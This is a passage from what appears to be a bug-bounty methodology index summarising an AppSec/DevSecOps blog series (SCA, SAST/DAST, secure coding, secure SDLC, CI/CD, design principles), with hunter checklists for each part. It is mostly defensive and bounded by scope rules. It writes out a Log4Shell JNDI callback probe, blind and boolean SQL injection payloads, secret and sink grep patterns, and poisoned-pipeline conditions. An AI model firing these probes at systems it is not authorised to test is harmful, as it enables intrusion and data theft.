- How to defend — table (SCA fail on high+, live SBOM CycloneDX/SPDX, pin + lockfile / `npm ci` / hashed installs, Dependabot/Renovate, scoped private registry + claimed names); syft+grype; Trivy CI job; `npm ci`, pinned `requirements.txt` with hashes; `.github/dependabot.yml`; `.npmrc` scope to Artifactory with `_authToken=${NPM_TOKEN}`.
- Hands-on TryHackMe Intro to Pipeline Automation — internal / external (jQuery) / PyPI / Log4j; try `trivy fs .` or `grype dir:.` on an old `log4j-core` or `lodash`.
- Good practice & pitfalls, hands-on practice (syft+grype, isolated Log4Shell lab, Dependabot), FAQ, references (OWASP A06:2021, Dependency-Check, CycloneDX, CISA Log4j, NIST SP 800-161, Alex Birsan dependency-confusion research).
### Techniques, checks & commands
- Recon sources for internal package names / registry layout (feeds the dependency-confusion card's P0):
  - `.npmrc` (repo or exposed on a web root / in a Docker image / CI artifact): a line like `@myorg:registry=https://artifactory.myorg.local/api/npm/npm/` names the internal scope AND the private registry host; scopes NOT bound this way fall back to public npm. A literal `//<registry>/:_authToken=<value>` (instead of `${NPM_TOKEN}`) is a leaked publish/read token → secrets workflow (report, never use).
  - `.github/dependabot.yml` lists every `package-ecosystem` and `directory` → tells you which manifests exist and where, even when the repo is large.
  - Exposed SBOMs (`sbom.json`, CycloneDX/SPDX) list every component@version incl. internal ones — both an internal-name source and a vulnerable-component map.
  - Signal for confusion: an internal-looking name (`internal-auth-lib`, `@myorg/...` used unscoped) absent from the public registry; resolver prefers highest version across registries → public `99.0.0` wins.
- Vulnerable-components hunting (A06:2021): read versions from bundles/headers/SBOM/lockfiles → `grype dir:.` / `grype sbom:sbom.json --fail-on high` / `trivy fs --scanners vuln --severity HIGH,CRITICAL --exit-code 1 .` against the recovered manifests (desk-side) → each hit is `unreached` until the vulnerable code path is reached on the target.
- Internal shared libraries: an internal lib used across many apps has no CVE feed/Dependabot; once a bug is proven in one in-scope app built on it, check sibling in-scope apps using the same lib (same root cause → dedup as one finding with affected-asset list per program rules).
- Log4Shell probe shape: `${jndi:ldap://<oob-host>/<unique-token>}` placed in any field that gets logged (User-Agent, username, chat message, other headers). Floor: OOB DNS/LDAP callback only (DNS-only lookup is the benign proof); never serve a class or achieve execution.
- Pinning observables: absence of a lockfile / use of `npm install` instead of `npm ci` / unpinned `requirements.txt` in a target's build means version drift → what's deployed may differ from the repo; trust the deployed fingerprint over the repo.
### Maps to
- methodology/cards/vuln/dependency-confusion.md · methodology/cards/vuln/jndi-java-naming-and-directory-interface-and-log4shell.md · methodology/cards/tech/artifactory-hacking-guide.md · methodology/cards/recon/github-leaked-secrets.md · skills: `dependency-confusion`, `supply-chain-attack-recon`, `rce`

## Application Security & DevSecOps: Part 7 - Testing, Security Testing and the SAST/DAST/IAST/RASP Landscape
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-7-testing-security-testing/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-7-testing-security-testing.md
relevance: appsec-code-review (+ web-bb-support: where scanners are blind)
### Topics (complete)
- Key Takeaways — QA vs security testing; unit/integration/regression; SAST source→sink + false positives; DAST attacks running app; IAST instruments, RASP defends in prod; security gate vs quality gate; no silver bullet (logic + access control need humans); wiring cost.
- What "testing" means — QA (works correctly?) vs security (can it be abused?).
- Unit testing — one function; `withdraw()` example with `pytest.raises(ValueError)` (balance never negative).
- Integration testing — bugs at the seams between unit-tested functions.
- Regression testing — re-run old tests; many security bugs are correctness bugs (off-by-one, missing validation, broken state transition).
- What SAST checks — source (untrusted input) → sink (SQL, shell, HTML) taint tracing; example `request.args["name"]` concatenated into `db.execute`; strengths (early, all paths) vs false positives (misses framework sanitisers / unusual filters).
- SAST as a security gate — block deploy on critical/high/(medium).
- How DAST differs — attacks running staging/UAT build over URL; time-based SQLi `GET /search?q=1'%20OR%20SLEEP(5)--%20-`; sees behaviour not code; fewer FPs; only reachable surface.
- SAST vs DAST vs IAST vs RASP — comparison table (goal, when, visibility, needs running app, FP rate ~30–50% untuned SAST vs ~5–10% IAST, RASP overhead ~3–15%, only RASP blocks); TryHackMe quiz (DAST needs running app).
- Which to run where — decision table (SAST IDE/PR; DAST staging; IAST instrumented staging; RASP prod; manual pentest for logic/access control).
- Tools you'll see — SAST (Semgrep, SonarQube, Bandit, Brakeman; Checkmarx, Veracode, Fortify); DAST (ZAP, Nikto; Burp Enterprise, Invicti, StackHawk); IAST (Contrast Community; Contrast, HCL AppScan); RASP (Contrast Protect, Imperva, Waratek); SCA/SBOM (Trivy, Grype, Syft, OSV-Scanner; Snyk, Mend, Black Duck, Dependabot); secrets (Gitleaks, TruffleHog; GitGuardian, GitHub secret scanning); IaC/containers (Checkov, Trivy, KICS; Wiz, Prisma, Aqua); API (ZAP, Schemathesis; 42Crunch, Salt, Burp); OWASP Benchmark.
- How controls layer across the SDLC — design TM; pre-commit/PR secrets+fast SAST+SCA+IaC; build SBOM+container; QA/staging IAST+DAST+API authz tests; pre-release risk gates + pentest; prod WAF+RASP+monitoring.
- Do tools replace a pentester — no; blind spots: business logic (KYC docs "verified" via an alternate submission path; skipping a step, negative value, reversed order in finance flows) and access control (IDOR — no malicious payload to match).
- Wiring tools into the pipeline — scan time (full SAST hours/day), performance vs deadline, integration point (full vs incremental), gate placement; PR fast checks → scheduled full SAST/SCA → staging DAST/IAST → severity gate.
- What the four acronyms don't cover — SCA+SBOM, leaked secrets (history, live verification), IaC/containers, API authorization (BOLA/BFLA vs OWASP API Top 10), ASPM correlation (EPSS, CISA KEV, reachability), WAF vs RASP (fail/bypass differently); risk-based gates, suppressions with owner/reason/expiry; metrics (coverage, escape rate, FP rate, MTTR).
- Hands-on TryHackMe (No / DAST / SAST); good practice & pitfalls; hands-on practice (pytest, Semgrep vs ZAP on Juice Shop, logic bypass); FAQ (SAST vs DAST, replace pentester, FP cause, gate placement, IAST vs RASP, RASP vs WAF, SCA vs SAST, what first); references (OWASP WSTG business logic, CWE Top 25, EPSS, KEV, DBIR).
### Techniques, checks & commands
- Where to hunt on a "mature, fully-scanned" target (the post's own list of tool blind spots — prioritise these):
  - Business logic: multi-step flows where a step can be skipped or reordered (KYC/verification, checkout, payout); negative or reversed values in money/quantity fields; alternate submission paths for documents that reach "verified" state without the strict checks. Test on own accounts; no real money movement.
  - Access control: BOLA (swap object id), BFLA (call admin/privileged function as low role), token-value swaps — there is no payload, so scanners and WAF/RASP signatures don't fire; these survive every pipeline gate.
  - Unit-test intent as an oracle: if a public repo has tests like `test_cannot_go_negative`, the invariants the devs care about are listed — target the code paths those tests don't cover (integration seams, alternate endpoints doing the same operation).
- SAST taint model for manual review: enumerate sources (`request.args`, `request.form`, headers, `req.body`, `req.query`, `$_GET`/`$_POST`, path params) → follow to sinks (`execute(`/`query(` with string concat or f-strings, `os.system`/`subprocess(..., shell=True)`/`exec`, raw HTML output/`innerHTML`/`|safe`/`dangerouslySetInnerHTML`) → check for validator/encoder on the path. SAST misses custom-filter bypasses and cross-file flows; that is the manual reviewer's gap to exploit.
- DAST-style blind SQLi confirm: `GET /search?q=1'%20OR%20SLEEP(5)--%20-` → ~5 s delay vs baseline = input reaches DB. Floor: single short delay, repeated twice for determinism, never heavy/stacked sleeps.
- Pipeline-schedule gaps: PR gates run only fast SAST/secret scan; full SAST/SCA are scheduled; DAST runs against staging. Implications: (1) staging/UAT hosts exist (`staging.`, `uat.`, `preprod.`) — only test if in scope; (2) newly merged code between scheduled full scans has had only shallow scanning → fresh features/JS chunks are higher-yield.
- WAF vs RASP: they "fail and bypass differently" — a payload blocked at the edge (WAF, generic block page) may reach the app via an alternate host/origin or encoding; RASP blocks inside the runtime (app-shaped error). Distinguish the blocker from the response shape before choosing a bypass.
- Tool names worth knowing for white-box: Brakeman (Rails SAST), OSV-Scanner (deps), Schemathesis (spec-driven API fuzzing for authz/BOLA test generation), KICS (IaC), TruffleHog (verifies live creds).
- Prioritising known-CVE leads: EPSS score + CISA KEV membership + reachability → rank which version-banner leads to chase first (still `unreached` until reached).
### Maps to
- methodology/cards/tool/code-review-tools.md · methodology/cards/vuln/business-logic-vulnerabilities.md · methodology/cards/vuln/idor.md · methodology/cards/vuln/web-api-pentesting.md · methodology/cards/vuln/sql-injection.md · methodology/cards/vuln/proxy-waf-protections-bypass.md · skills: `business-logic`, `idor`, `security-review`, `waf-bypass`

## Application Security & DevSecOps: Part 8 - Secure Coding: Five Mistakes a Developer Must Not Make
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-8-secure-coding-pitfalls/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-8-secure-coding-pitfalls.md
relevance: appsec-code-review (core) + web-bb-core (IDOR, info disclosure, misconfig)
### Topics (complete)
- Key Takeaways — five mistakes (input validation, authN/authZ, hardcoded secrets, leaky errors, insecure defaults); never trust input across any trust boundary; front-end validation ≠ security; authN ≠ authZ → IDOR; secrets = attacker just logs in; generic errors + secure logs with correlation IDs; change defaults (`admin/admin`, public buckets, permissive CORS); OWASP Top 10 2021 mapping.
- The five mistakes at a glance — 1→A03 Injection; 2→A01 Broken Access Control; 3→A02 Cryptographic Failures / A07; 4→A09 Logging & Monitoring; 5→A05 Security Misconfiguration.
- Mistake 1 Missing input validation — every input (form, URL param, header, upload, JSON, service-to-service call) untrusted; trust boundaries incl. internal service-to-service (breached host, poisoned dependency, confused deputy); why front-end validation is not security (Burp bypasses JS rules); attack family (SQLi, command injection, path traversal/file read, unrestricted upload/web-shell, SSTI, XSS); vulnerable Flask `/search` string-concat SQL (`?name=' OR '1'='1`); fix + correction: allow-list regex is defence-in-depth, parameterised query is the real fix; order: safe sink first, edge validation second.
- Mistake 2 AuthN vs AuthZ & IDOR — definitions; 401 vs 403 flow; IDOR horizontal (user 2's profile as user 1) and vertical (admin function as normal user); vulnerable `/api/users/<int:user_id>` → `find_one(id=user_id)`; lecture fix (`current_user.id != user_id and not current_user.is_admin` → 403); stronger pattern `/api/me` scoping by session id; centralise authz; demo leaked another user's profile incl. password hash.
- Mistake 3 Secret management — secret vs config; leaked secret = indistinguishable legit login; scenarios (ATO via hardcoded admin creds from public repo/leaked build/decompiled app, cloud abuse, third-party API abuse incl. LLM keys billed to you, supply-chain via registry/CI token); vulnerable `DB_PASSWORD = "..."`, `AWS_SECRET_ACCESS_KEY = "wJalr..."`; fix: secret manager (AWS Secrets Manager, Azure Key Vault, HashiCorp Vault, GCP Secret Manager), env injection per environment (dev/UAT/prod), rotation, Gitleaks/TruffleHog in pipeline.
- Mistake 4 Error handling & logging — stack trace leaks framework/version/server/paths/library versions/query fragments; debug behaviour shipped to prod; vulnerable `return traceback.format_exc(), 500`; fix generic message + `uuid4().hex` correlation id, full detail logged server-side; logging done right (no passwords/tokens/keys/PII, mask, correlation IDs, restrict log access); too much logging = exposure, too little = A09.
- Mistake 5 Insecure defaults — default creds (`admin / admin`), permissive access (`public-read: true` bucket, DB without auth, `CORS: *`, debug endpoint), unneeded features (sample apps, admin consoles, directory listing, verbose banners); scenarios (data exposure, unauthorised write, resource takeover, cross-origin theft); fix: change creds, least privilege, explicit CORS allow-list (never `*` with credentials), disable unused, hardened baseline in IaC + IaC scanner.
- Putting it together — five-point secure-coding checklist per feature/PR.
- Hands-on practice (Juice Shop/DVWA, IDOR drill, Gitleaks/TruffleHog, debug vs prod mode), FAQ, references (OWASP cheat sheets: input validation, SQLi prevention, authorization, secrets, error handling, logging).
### Techniques, checks & commands
- Code-review grep pack per mistake (hunter extension of the post's Python examples; run with `rg -n` over an in-scope/public repo or recovered source maps):
  - **M1 injection sinks**
    - Python: `rg -n "execute\(\s*(f[\"']|[\"'].*[\"']\s*(\+|%)|.*\.format\()"` · `rg -n "os\.system\(|subprocess\.\w+\(.*shell=True|eval\(|exec\(|render_template_string\(|yaml\.load\(|pickle\.loads\("`
    - Node/JS: `rg -n "\.(query|raw)\(\s*\`[^\`]*\$\{"` · `rg -n "child_process|\bexec\(|execSync\(|new Function\(|\beval\(|res\.send\(req\.|innerHTML\s*="`
    - PHP: `rg -n "(mysqli_query|->query|pg_query)\(.*\\\$_(GET|POST|REQUEST|COOKIE)"` · `rg -n "\b(system|shell_exec|passthru|popen|proc_open|unserialize)\(|include(_once)?\s*\(?\s*\\\$_"`
    - Java: `rg -n "(createStatement|executeQuery|executeUpdate|prepareStatement)\(.*\+"` · `rg -n "Runtime\.getRuntime\(\)\.exec|new ProcessBuilder"`
    - Ruby/Rails: `rg -n "find_by_sql|\.where\(\s*\"[^\"]*#\{|\.order\(params|system\(|\`.*#\{|eval\("`
    - Go: `rg -n "\.(Query|Exec|QueryRow)\(\s*fmt\.Sprintf|exec\.Command\(\"(ba)?sh\", \"-c\"|template\.HTML\("`
    - .NET: `rg -n "new SqlCommand\(\s*\".*\"\s*\+|Process\.Start\("`
    - Then confirm the source: `request.args`/`request.form`/`req.query`/`req.body`/`req.params`/`$_GET`/`params[`/headers reaching the sink with no parameterisation. An allow-list regex alone (e.g. `re.fullmatch(r"[A-Za-z0-9 ._-]{1,40}", name)`) is not the fix — check what the allowed set still permits at that sink (e.g. `.`/`-` for paths/flags).
  - **M2 missing authZ (IDOR/BFLA)**
    - Flask: routes with `<int:...id>` / `<...id>` whose body calls `find_one(id=...)`/`.get(...)`/`query.get(` with no `current_user` comparison; routes missing `@login_required`.
    - Express: `findById\(req\.params\.\w+\)` / `findOne\(\{\s*_id:\s*req\.(params|body|query)` without an `owner`/`userId: req.user.id` filter.
    - Django: `objects\.get\(pk=` / `get_object_or_404\(\w+, pk=` without `user=request.user`; Rails: `\w+\.find\(params\[:id\]\)` vs scoped `current_user.\w+.find`.
    - Pattern tell: the app has a safe `/api/me` (id from session) AND a legacy/admin `/api/users/<id>` — test the id-param twin. Also: authz done in a decorator on one verb only (GET) but not PUT/DELETE of the same resource.
  - **M3 hardcoded secrets**: `rg -n "AKIA[0-9A-Z]{16}|-----BEGIN [A-Z ]*PRIVATE KEY|(?i)(password|passwd|secret|api_?key|token)\s*[:=]\s*[\"'][^\"']{8,}"`; plus `gitleaks detect --source .` / `trufflehog git file://.` (TruffleHog can verify liveness — only on findings the program permits verifying). Sources where hunters find them: public repos, leaked builds, decompiled mobile apps, JS bundles/source maps.
  - **M4 error leakage**: `rg -n "traceback\.format_exc\(\)|DEBUG\s*=\s*True|app\.run\(.*debug=True|err\.stack|display_errors\s*=\s*On|customErrors mode=\"Off\"|include-stacktrace=always"`; logging secrets: `rg -n "log\w*\.(info|debug|error|warn)\(.*(password|token|secret|authorization)"`.
  - **M5 insecure defaults**: `rg -n "acl\s*=\s*\"public-read|Access-Control-Allow-Origin.*\*|cors\(\{[^}]*origin:\s*(true|\"\*\")|autoindex on|Options \+Indexes|admin:admin|\"admin\",\s*\"admin\""`.
- Black-box twins of the five mistakes (what to fire on a live in-scope target):
  - M1: client-side-only validation → replay the request from Burp/devtools with the field outside the JS rule (non-numeric in a numeric field, negative qty, oversize) → server accepts = no server-side validation; then pick the sink-appropriate class. Classic confirm `?name=' OR '1'='1` → full-table return (Floor: observe row count/one redacted row, no dump).
  - M2: IDOR drill — log in as controlled A, capture request with object id, swap to controlled B's id → B's data returned = horizontal; call admin-only function as A = vertical. One object per sibling endpoint. The post's demo leaked a password hash in a profile endpoint — check profile JSON for over-returned fields (hash, tokens, internal flags) even on your own record.
  - M4: trigger an unhandled exception with benign malformed input (wrong type `id=abc` / `id[]=1`, malformed JSON, unexpected content-type) → full stack trace / framework banner / file paths in the 500 body = info disclosure (low alone; use it to fingerprint versions → route to tech cards). A generic body with a correlation id (`{"error": "...", "id": "<hex>"}`) = handled.
  - M5: default creds on in-scope admin consoles / sample apps — Floor note: logging in with a vendor default credential is "a credential the target did not issue in this run"; get explicit operator/program go-ahead before trying, stop at the login-success proof. `CORS: *` matters only with credentials or a reflected origin + `Access-Control-Allow-Credentials: true`; directory listing and sample apps are surface, not impact.
- Internal service-to-service boundary (post's point): data from "internal" services is also untrusted → second-order paths: input stored by one service and consumed unsafely by another (second-order SQLi, stored XSS in an admin/back-office viewer, SSRF via a value another service fetches).
### Maps to
- methodology/cards/tool/code-review-tools.md · methodology/cards/vuln/idor.md · methodology/cards/vuln/sql-injection.md · methodology/cards/vuln/command-injection.md · methodology/cards/vuln/sensitive-information-exfiltration.md · methodology/cards/recon/github-leaked-secrets.md · methodology/cards/vuln/cors-bypass.md · methodology/cards/tech/debug-and-admin-endpoints.md · methodology/cards/vuln/second-order-injection-sqlmap.md · methodology/cards/vuln/mass-assignment-cwe-915.md · skills: `idor`, `sqli`, `command-injection`, `cors`, `security-review`, `bb-local-toolkit` (language-specific grep)

## Application Security & DevSecOps: Part 9 - Secure SDLC: Building Security Into Every Phase
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-9-secure-sdlc/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-9-secure-sdlc.md
relevance: reference-only (process) with web-bb-support side notes
### Topics (complete)
- Key Takeaways — no silver bullet; secure delivery = Secure SDLC + Secure CI/CD; five phases; inject security per phase; requirements (security reqs, data classification, compliance PCI DSS / banking regulator / GDPR); design (architecture review + threat modeling); implementation (ASVS, SAST + manual review, secret manager); testing (pentest + DAST); deployment (change control, artifact integrity, hardening, logging).
- Is there a single switch — "defensibly secure" rather than perfect; Secure SDLC vs Secure CI/CD split.
- What is the SDLC — Requirements (BA → product owner; car-marketplace example), Design (2/3-tier, microservices vs monolith, language/framework/infra), Implementation, Testing (QA/QC vs requirements), Deployment (UAT → prod, on-prem/cloud); security counterpart per phase.
- Phase 1 Secure requirements — define security requirements (auth method, password complexity, OTP/MFA, HTTPS, hardened servers); classify data (public car prices vs PII/cardholder → encrypt, restrict, mask in logs); regulatory/compliance (PCI DSS, central bank rules, GDPR); cheapest point.
- Phase 2 Secure design — secure architecture review (does design implement reqs? gaps) + threat modeling (use cases/flows, trust boundaries, threats, mitigations back to architects).
- Phase 3 Secure implementation — secure coding practices (Part 8 five pitfalls + framework-specific; OWASP ASVS, Secure Coding Practices QRG, Proactive Controls); secure code review (SAST + manual white-box: find in code, confirm on running build); secret handling via secret manager.
- Phase 4 Secure testing — pentest on UAT for logic/access control/intent; DAST fuzzing known classes against a running URL / built mobile app.
- Phase 5 Secure deployment — change control/approval (Netflix fully automated vs approval cycles); artifact integrity (hash compare + signature verify, cosign); environment hardening (no known vulns, only needed ports e.g. 443, no default creds, confirmed prod not leftover test box, patched); logging for SOC/IR/owners (no secrets/PII).
- Secure SDLC at a glance table; frameworks (Microsoft SDL, OWASP SAMM, BSIMM, NIST SP 800-218 SSDF).
- Good practice & pitfalls (shift left but don't skip right, classify data first, threat model on paper, pair SAST with humans, verify what you ship, harden the target, log events not payloads, SDLC is only half).
- Hands-on practice (secure requirements doc, threat model, ASVS slice, SHA-256 + cosign, Lynis hardening audit), FAQ, references (FIPS 199, PCI DSS, CIS Benchmarks, SLSA, Proactive Controls).
### Techniques, checks & commands
- Data classification as an impact lens for honest severity: what the target itself would classify as sensitive (PII, cardholder data, credentials) vs public (listing prices) drives impact in the SEVERITY-RUBRIC; an IDOR on public-class data is low regardless of mechanism.
- Compliance hints at what must exist: a payments flow (PCI DSS) or banking app implies MFA/OTP, masking, audit logging requirements → missing OTP on a sensitive action or unmasked PAN/PII in a response/log export is a concrete deviation to test for (own account data only).
- White-box confirm loop the post describes (finding in code → exploit on the running build) is exactly the hunter's source-assisted workflow: SAST/grep candidate → stage a single request on the in-scope deployment → validator oracle.
- Deployment-hardening failures visible from outside: "leftover test box" (forgotten UAT/staging/dev host with `admin/admin`, extra ports, outdated packages) is the classic recon win — rank forgotten non-prod hosts in scope high in COVERAGE-MODEL host ranking; only 443 expected on a prod web host, so any additional open admin ports on an in-scope host are surface.
- Hardening tool names: Lynis (host audit), CIS Benchmarks.
### Maps to
- methodology/COVERAGE-MODEL.md · methodology/SEVERITY-RUBRIC.md · methodology/cards/tool/code-review-tools.md · methodology/cards/tech/debug-and-admin-endpoints.md · methodology/cards/recon/external-recon-methodology.md

## Application Security & DevSecOps: Part 10 - Secure CI/CD: Hardening the Pipeline, SCM and Dependencies
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-10-secure-cicd/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-10-secure-cicd.md
relevance: web-bb-support (CI/CD & supply-chain attack surface)
### Topics (complete)
- Key Takeaways — secure delivery = Secure SDLC + Secure CI/CD; CI vs CD; risks: expanded attack surface + high-privilege identities; harden SCM, pipeline/execution environment, dependencies (confusion, typosquatting, maintainer ATO).
- What is CI/CD — CI (write/build/run/collaborate) vs CD (deliver to servers/users); benefits (early issue detection, collaboration); recap of Part 4 catalogue.
- Risks CI/CD introduces — 1 attack surface expands (more people/tools/runners touch code); 2 high-privilege identities (pipeline needs admin to deploy).
- Component 1 Securing SCM (GitHub/GitLab/Bitbucket) — no auto-merge; mandatory un-bypassable PR review; protected branches; signed commits (non-repudiation); MFA; restrict forking of private repos; least-privilege permission review; lock "make public" (disgruntled-employee leak).
- Component 2 Securing the pipeline & execution environment — plumbing analogy; stage flow (deploy to QA, security env, checks, deploy scripts, route findings, feed secrets); tools Jenkins, GitHub Actions, GitLab CI/CD, Azure DevOps; why pipelines (automation, configurability, consistency); hardening: isolated build nodes per purpose, encrypted node-to-node comms, IP-restricted component access (only Jenkins IP reaches server), IaC/SAST/DAST scanning of pipeline code, logging privileged-account misuse, MFA, limit break-glass/bypass steps; mapping to CICD-SEC-4/6/7/10.
- Component 3 Securing dependency management — NPM/PyPI/Maven/Gradle/NuGet; internal vs third-party; CI/CD auto-pull/auto-execute + scale (1,000 pipelines × one poisoned lib); three supply-chain attacks: dependency confusion (watch registry for deleted/renamed/broken names, publish same name higher version), typosquatting (`requets` vs `requests`), maintainer account takeover (legit name, hijacked maintainer); fixes table; defences: private/local registry with review cycle, pin versions, integrity verification (npm ci EINTEGRITY on lockfile hash mismatch).
- Secure CI/CD model at a glance (SCM / pipeline / dependencies controls).
- Good practice & pitfalls (pipeline = production, no unreviewed path to main incl. admins, isolate + least privilege, scan pipeline's own code, never trust a dependency, log privileged actions, both halves).
- Hands-on practice (branch protection, commit signing, least-privilege job token, scoped registry, `npm ci` / `pip install --require-hashes`), FAQ, references (OWASP CI/CD Security Cheat Sheet, OWASP SCVS, SLSA threats overview, Birsan).
### Techniques, checks & commands
- New dependency-confusion trigger from the post: names that BECOME available — an internal or public package that was deleted, renamed or broken on the public registry while still referenced in manifests/lockfiles/docs. Recon: diff referenced package names against registry existence; a 404 for a name still referenced = squat-able (operator-approved benign canary only, per dependency-confusion card P3).
- Typosquat check (desk): for each dependency in a recovered manifest, look for one-character-off names (`requets`/`requests`) actually present in the manifest — a typo'd dependency already installed by the target that resolves to an unowned/third-party package is a real finding lead; do not register lookalike packages without explicit program authorisation.
- Maintainer-takeover surface: packages owned by the target org whose maintainer accounts use expired-domain emails (registry metadata lists maintainer email domain) → domain re-registration = account recovery → publish rights. Passive verification only (domain availability + maintainer email on registry page); reporting this is common in programs that scope their published packages — never actually re-register/recover without authorisation.
- Integrity enforcement observables: `npm ci` (fails `EINTEGRITY` on hash mismatch) and `pip install --require-hashes` in a target's build = pinned; plain `npm install`/`pip install` without hashes = drift-able.
- PPE (poisoned pipeline execution) desk checks for public repos of an in-scope org (hunter extension; Part 4 CICD-SEC-4):
  - GitHub Actions `on: pull_request_target` (or `workflow_run`) jobs that `actions/checkout` the PR head (`ref: ${{ github.event.pull_request.head.sha }}` / `head.ref`) and then run build/test/install scripts → fork code runs with repo secrets and a write-scoped `GITHUB_TOKEN`.
  - Script injection: `run:` steps interpolating attacker-controlled context directly — `${{ github.event.issue.title }}`, `${{ github.event.issue.body }}`, `${{ github.event.comment.body }}`, `${{ github.event.pull_request.title }}`, `${{ github.event.pull_request.head.ref }}` — on `issues`/`issue_comment`/`pull_request_target` triggers.
  - `runs-on: self-hosted` on a public repo (fork PRs can reach a persistent runner); missing top-level `permissions:` block (default token scope); third-party actions pinned to tags/branches instead of SHAs.
  - GitLab `.gitlab-ci.yml` / Jenkins multibranch `Jenkinsfile` that build fork/MR branches with protected variables exposed.
  - Floor: these are read-only YAML reviews. Demonstrating PPE requires opening a PR/issue on the target's repo — only if the program explicitly scopes its repos/CI; benign marker only (e.g. echo a unique token into the job log), never print or exfiltrate secrets.
- SCM-hardening gaps visible externally: private-to-public repo flips (an org's repo that recently became public — historical commits may hold secrets; feed github-leaked-secrets), forks of formerly-private repos, admin-bypass on branch protection (not testable from outside; don't attempt).
- Exposed pipeline infrastructure: Jenkins/GitLab/Azure DevOps/Drone on in-scope hosts without IP restriction (the post's "only the Jenkins IP talks to the server" control implies these should not be internet-reachable) → anonymous access to job configs/console logs (secrets in build logs) is the confirm rung.
### Maps to
- methodology/cards/vuln/dependency-confusion.md · methodology/cards/recon/github-leaked-secrets.md · methodology/cards/tech/git.md · methodology/cards/tech/debug-and-admin-endpoints.md · methodology/cards/tech/artifactory-hacking-guide.md · skills: `supply-chain-attack-recon`, `dependency-confusion`, `tech-saas-devtools`, `rce`

## Application Security & DevSecOps: Part 11 - Secure Design Principles: Least Privilege, Defense in Depth and Fail-Safe Defaults
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-11-secure-design-principles/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-11-secure-design-principles.md
relevance: appsec-code-review (+ web-bb-support: fail-open, client-side secrets, IDOR)
### Topics (complete)
- Key Takeaways — principles applied together; least privilege; separation of duties (maker/checker); defense in depth (firewall → WAF → authN → authZ); fail-safe defaults (deny on error); open design (no obscurity); Saltzer & Schroeder 1975.
- Is secure design one control or many — interlocking principles.
- Principle 1 Least privilege — assume compromise, bound blast radius; vulnerable `GRANT ALL PRIVILEGES ON DATABASE shop TO app_user` (SQLi inherits DROP/exfil/tamper) → fixed `GRANT SELECT ON orders, products`; demo: injected DROP/UPDATE rejected "permission denied"; applies to cloud IAM, service accounts, container capabilities, API scopes, OS users.
- Principle 2 Separation of duties — maker/checker; vulnerable GitLab-style job `docker build` + `kubectl apply -f k8s/prod/` (push = prod deploy); fix PR approvals + separate production approval gate; separation of privilege (two keys, dual-control wire transfer).
- Principle 3 Defense in depth — layered infra (firewall, WAF, in-app); vulnerable Express `app.get("/api/users/:id", requireLogin, ...)` authN without authZ → IDOR; fixed second gate `req.user.id !== req.params.id && !req.user.isAdmin → 403`.
- Principle 4 Fail-safe defaults — deny on error/unknown; vulnerable `can_access` `except Exception: return True` (auth service down → everyone in); fixed log + `return False`; demo fail-open 200 vs fail-safe 403 during outage.
- Principle 5 Open design — no security by obscurity; vulnerable `const API_KEY = "sk_live_..."` in frontend JS sent as `x-api-key`; fix: rotation, rate limiting per key/IP, gateway controls, keep secrets server-side.
- Five principles at a glance table; fuller Saltzer & Schroeder set (economy of mechanism, complete mediation, least common mechanism, psychological acceptability).
- Good practice & pitfalls (breach assumed, one mistake not fatal, maker/checker in pipeline, fail closed — audit every try/except/default/timeout, no client secrets, apply together).
- Hands-on practice (tighten privileges, maker/checker gate, add second layer, fail-closed audit, `grep -rE "sk_|api[_-]?key|token"` on frontend bundle), FAQ, references (OWASP Security by Design, Secure Product Design cheat sheet, NIST SP 800-160 v1, CWE-636 Not Failing Securely, OWASP A04:2021 Insecure Design).
### Techniques, checks & commands
- Fail-open (CWE-636) — code review greps:
  - Python: `rg -n -A2 "except( Exception)?( as \w+)?:" | rg "return True|pass$|allow"` · Node: `rg -n "catch\s*\(\w*\)\s*\{\s*(return\s+)?next\(\)|\.catch\(\s*\(\)\s*=>\s*next\(\)\)"` · Ruby: `rescue( => \w+)?\s*$` followed by `true` · Java: `catch \(\w+ \w+\) \{\s*return true;` · also default branches in `switch` on role/permission that return allow, and timeout handlers that skip the check.
  - Black-box: make the authZ/authN dependency error on ONE request without affecting availability — malformed-but-parseable token/cookie (bad base64, `null`, empty string, wrong type such as an array/object where a string is expected), unexpected content-type, missing optional auth header the middleware assumes present, unknown role/tenant value — and compare against the baseline deny. 200 with protected data where baseline was 401/403 = fail-open. Floor: never induce an outage of the auth service; single malformed requests only.
- Defense-in-depth gap = authN without per-object authZ: Express `requireLogin` (or `@login_required`, `authenticate`) middleware on a route whose handler does `db.users.find(req.params.id)` and returns it → IDOR. Review rule: for every route with an id param, look for the second gate after the login middleware.
  - Check/use mismatch to look for when a gate exists: the authz check reads one value while the lookup uses another (e.g. check `req.params.id`, fetch by `req.query.id`/`req.body.id`; check first of duplicated params, use last) → parameter-pollution / mass-assignment bypass of a present check. Also strict-compare type mismatch (`req.user.id` number vs `req.params.id` string with `!==`) — devs "fixing" it often introduce loose or partial checks; re-test such endpoints.
- Least privilege as severity input: when a SQLi is confirmed, establish privileges with benign read-only introspection (`current_user`, `SELECT has_table_privilege(...)`, `SHOW GRANTS`) — never attempt DROP/UPDATE to "prove" write. GRANT ALL vs SELECT-only changes the demonstrated ceiling.
- Separation-of-duties gap in CI: a pipeline job that both builds and runs `kubectl apply -f k8s/prod/` on any push means repo write = prod deploy; pair with any leaked repo/CI token or PPE condition (Part 10) to describe impact — describe, never exercise.
- Open design / client-side secrets (black-box, high-yield): grep downloaded JS bundles and source maps: `grep -rE "sk_|api[_-]?key|token"`; plus `sk_live_`, `x-api-key`, `Authorization: Bearer` literals. A secret that the backend treats as a server credential (e.g. a pricing/admin API accepting the static `x-api-key`) → test what that key authorises (read-only, own-scope proof) and whether it is rate-limited per key. Distinguish publishable keys (`pk_live_`, Maps/Firebase web keys — designed public; only a finding if restrictions are missing and impact is shown) from secret keys (`sk_live_` — report; never use to transact; Floor: no payment-system abuse).
- Separation of privilege (dual control) as a business-logic test: flows that need two approvers (wire transfers, role grants, refunds) — test whether one controlled account can act as both maker and checker (approve own request, replay approval token for a different request).
### Maps to
